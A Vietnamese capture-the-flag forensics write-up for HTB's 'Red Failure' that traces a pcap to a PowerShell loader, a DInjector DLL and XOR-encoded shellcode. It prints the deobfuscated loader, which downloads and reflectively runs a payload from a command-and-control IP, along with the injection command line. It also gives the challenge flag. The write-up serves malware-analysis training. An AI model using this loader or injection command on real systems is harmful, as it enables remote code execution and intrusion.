---
title: "Red Failure"
description: "During a recent red team engagement one of our servers got compromised. Upon completion the red team should have deleted any malicious artifact or persistence..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcap tên `capture.pcap`
* **Description:** Trong một đợt red team gần đây, một trong các server của chúng tôi đã bị xâm nhập. Sau khi kết thúc, đội red team đáng lẽ phải xóa toàn bộ artifact độc hại và cơ chế persistence đã dùng trong dự án. Tuy nhiên các kỹ sư của chúng tôi vẫn phát hiện còn sót lại khá nhiều thứ. Do đó chúng tôi tin rằng vẫn còn những cơ chế khác đang hoạt động. Ta có thể phát hiện ra chúng bằng cách điều tra file network capture này không?
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
File `pcap` khá nhỏ với 96.5% gói tin bắt được là giao thức TCP, nên mình follow thẳng TCP stream.

Ở TCP stream 1, mình phát hiện một file `.ps1`:

![](/images/posts/red-failure/pic1.png)

Dùng [PowerShell Deobfuscator](https://minusone.skyblue.team/), mình deobfuscate được script PowerShell này:

```ps1
sv "YuE51" ([Type]"SySTeM.REFLEcTIOn.aSSemblY")
${a} = "currentthread"
${B} = "147.182.172.189"
${C} = 80

${E} = "9tVI0"
${f} = "z64&Rx27Z$B%73up"
${g} = ("C:f3hWindowsf3hSystem32f3hsvchost.exe".R`eplace("f3h", "\"))
${h} = "notepad"
${I} = "explorer"
${j} = "msvcp_win.dll"
${k} = "True"
${l} = "True"
${MeThODS} = @( "remotethread", "remotethreaddll", "remotethreadview", "remotethreadsuspended";)
if (${mEThOdS}.Contains.Invoke("currentthread")){
	${h} = (& "start-process" -WindowStyle "Hidden" -PassThru ${H}).I`d
}
${METhODS} = @( "remotethreadapc", "remotethreadcontext", "processhollow";)
if (${mEthODS}.Contains.Invoke("currentthread")){
	try {
		${I} = (& "get-process" ${I} -ErrorAction "Stop").Id
	}
	catch{
		${I} = 0
	}
}
${cMD} = "${A} /sc:http://${B}:${C}/${E} /password:${F} /image:${G} /pid:${H} /ppid:${I} /dll:${J} /blockDlls:${K} /am51:${L}"
${dAtA} = (& "iwr" -UseBasicParsing "http://147.182.172.189:80/user32.dll").C`ontent
${AssEM} = (ls "vaRIaBLe:yUE51").Va`lue::Load.Invoke(${dAtA})
${fLAGS} = [Reflection.bindingflags]"NonPublic,Static"
${clASs} = ${asSEm}.Gettype.Invoke("DInjector.Detonator", ${flAgS})
${EnTRY} = ${ClASS}.Getmethod.Invoke("Boom", ${fLAGS})
${EntRY}.I`n`voke(${nULL}, (, ${cmd}.Split.Invoke(" ")))
```

Script PowerShell này đóng vai trò là loader cho một file `.NET` dll ngụy trang dưới tên `user32.dll`. Nó chuẩn bị các tham số runtime của DInjector, tải DLL từ C2 server `147.182.172.189`, nạp thẳng vào bộ nhớ bằng `System.Reflection.Assembly.Load`, rồi gọi phương thức private static `DInjector.Detonator.Boom()`.

Payload shellcode đã mã hóa được host tại: `http://147.182.172.189:80/9tVI0`. Mật khẩu giải mã là: `z64&Rx27Z$B%73up`.

Script tạo ra một câu lệnh tương tự như sau:

```ps1
currentthread /sc:http://147.182.172.189:80/9tVI0 /password:z64&Rx27Z$B%73up /image:C:\Windows\System32\svchost.exe /pid:notepad /ppid:explorer /dll:msvcp_win.dll /blockDlls:True /am51:True
```

Ở TCP stream 2, mình thấy file `user32.dll` độc hại được tải từ C2 server qua một GET request:

![](/images/posts/red-failure/pic2.png)

Mình lưu malware về rồi dùng dnSpy mở lên để tìm hàm `Boom()`:

![](/images/posts/red-failure/pic3.png)

![](/images/posts/red-failure/pic4.png)

Có vẻ nó tải một shellcode từ URL của C2 server rồi gọi hàm `Decrypt()`, sử dụng AES-CBC với PKCS7 padding để giải mã shellcode. Key AES được tạo bằng cách băm SHA-256 trên tham số `/password` (UTF-8) từ command line. 16 byte đầu của blob đã mã hóa được dùng làm IV, còn phần còn lại được giải mã như ciphertext.

![](/images/posts/red-failure/pic5.png)

![](/images/posts/red-failure/pic6.png)

Quay lại file pcap, mình trích xuất được shellcode đã mã hóa ở TCP stream 3:

![](/images/posts/red-failure/pic7.png)

Sau khi tính key hash là `0996cb714b12ed96972979398e78724df2a1fa0a1c01372975fdb07e2a15ee15`, mình đưa shellcode lên CyberChef để decrypt:

![](/images/posts/red-failure/pic8.png)

Sau khi decrypt shellcode xong mình không biết làm gì tiếp với nó, vì ném vào `IDA` cũng không giúp ích được nhiều, cho tới khi mình tìm thấy bài viết này: [shellcode analysis](https://cyber00011011.github.io/CookingUpCyber/#shellCode-analysis-with-cyberChef). Bài viết giúp mình biết thêm một recipe khác là `Disassemble x86` để disassemble shellcode. Giờ chỉ cần chọn chế độ 64-bit hay 32-bit; sau khi thử cả hai thì bản 32-bit có vẻ chuẩn hơn.

Sau khi có mã assembly, mình xác định được một đoạn self-decoder trong shellcode này:
```text
fcmovnu st, st(1)
mov esi, 53D07C47h
fnstenv [esp-0Ch]
pop edx
sub ecx, ecx
mov cl, 48h
xor [edx+19h], esi
add esi, [edx+19h]
sub edx, -4
```

Đoạn decoder này gán key `53D07C47h` vào thanh ghi `esi`, cặp lệnh `fnstenv [esp-0Ch]` và `pop edx` là trick quen thuộc của shellcode x86 để lấy địa chỉ hiện tại của shellcode tại runtime. Sau đó decoder xóa `ecx` rồi dùng `mov cl` gán `0x48` vào 8 bit thấp của `ecx` để làm biến đếm vòng lặp, bắt đầu giải mã dữ liệu tại offset `0x19` tính từ base của shellcode.

Với mỗi khối 4 byte, nó XOR `DWORD` đã mã hóa với key hiện tại trong `esi`, sau đó cập nhật key bằng cách cộng thêm `dword` vừa giải mã. Nghĩa là key sẽ thay đổi sau mỗi khối được giải mã.

Nên mình viết một script Python để mô phỏng lại decoder:

```python
from pathlib import Path

p = bytearray(Path("9tVI0_shellcode_x86.bin").read_bytes())

key = 0x53D07C47
start = 0x19
count = 0x48

for i in range(count):
      off = start + i * 4
      d = int.from_bytes(p[off:off + 4], "little")
      d ^= key
      p[off:off + 4] = d.to_bytes(4, "little")
      key = (key + d) & 0xFFFFFFFF

Path("9tVI0_shellcode_x86_decoded.bin").write_bytes(p)
```

Sau khi giải mã, shellcode đã đọc được, mình chạy `strings` và lấy được flag:

![](/images/posts/red-failure/pic9.png)

### 3. Solution
1. **Kết quả:** Flag là `HTB{00000ps_1_t0t4lly_f0rg0t_1t}`
